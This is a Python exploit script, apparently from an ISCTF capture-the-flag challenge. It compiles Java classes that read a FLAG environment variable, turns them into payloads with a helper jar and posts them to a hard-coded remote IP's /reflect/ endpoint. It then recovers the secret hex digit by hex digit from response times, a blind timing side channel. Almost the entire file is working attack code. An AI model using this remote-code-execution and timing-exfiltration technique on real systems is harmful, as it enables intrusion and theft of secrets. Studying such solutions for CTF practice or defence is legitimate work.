import subprocess, os, time, sys

BASE = "/home/shirobana/web"
HOST = "http://110.42.47.164:32008/reflect/"
CLS = "MR"
D = BASE + "/mrdir"
os.makedirs(D, exist_ok=True)
GAP = 2.0
W = [0.6, 1.3, 2.7, 5.5]          # proven-stable superincreasing weights (max 10.1s)
hexs = "0123456789abcdef"
OUTF = BASE + "/main_progress.txt"

def gen_and_post(src_cls, timeout=14):
    subprocess.run(["java", "-jar", BASE + "/ecj.jar", "-21", "-cp", BASE + "/latch4.jar",
                    "-d", D, BASE + "/" + src_cls + ".java"], capture_output=True)
    pay = subprocess.run(["java", "-cp", BASE + "/classes:" + D + ":" + BASE + "/latch4.jar",
                          "Gen", D + "/" + src_cls + ".class"],
                         capture_output=True, text=True, cwd=BASE).stdout.strip()
    t = float(subprocess.run(["curl", "-s", "-o", "/dev/null", "-w", "%{time_total}",
                              "--max-time", str(timeout), "-X", "POST", "--data-urlencode", "b64=" + pay, HOST],
                             capture_output=True, text=True).stdout.strip())
    return t

def read_hex(idx):
    conds = " ".join("if(((h>>%d)&1)!=0) Thread.sleep(%d);" % (b, int(w*1000)) for b, w in enumerate(W))
    src = ('public class %s { public static void open() { int c=0; '
           'try { String f=System.getenv("FLAG"); if(f==null) f=System.getenv("flag"); '
           'if(f!=null && %d<f.length()) c=f.charAt(%d); } catch(Throwable e){} '
           'int h=(c>=48&&c<=57)?c-48:((c>=97&&c<=102)?c-87:15); '
           'try { %s } catch(Throwable e){} } }') % (CLS, idx, idx, conds)
    open(BASE + "/" + CLS + ".java", "w").write(src)
    t = gen_and_post(CLS)
    rem = t - 0.18
    val = 0
    for b in range(3, -1, -1):
        if rem >= W[b] - 0.28:
            val |= (1 << b)
            rem -= W[b]
    return val, t

body = ""
for i in range(6, 38):
    time.sleep(GAP)
    v, t = read_hex(i)
    ch = hexs[v] if v < 16 else "?"
    body += ch
    print("[%2d] %d '%s' t=%.3f" % (i, v, ch, t), flush=True)
    open(OUTF, "w").write("ISCTF{" + body + "}", ) ; open(OUTF, "w").write("ISCTF{" + body + "}")
print("BODY:", body, flush=True)
print("FLAG: ISCTF{" + body + "}", flush=True)
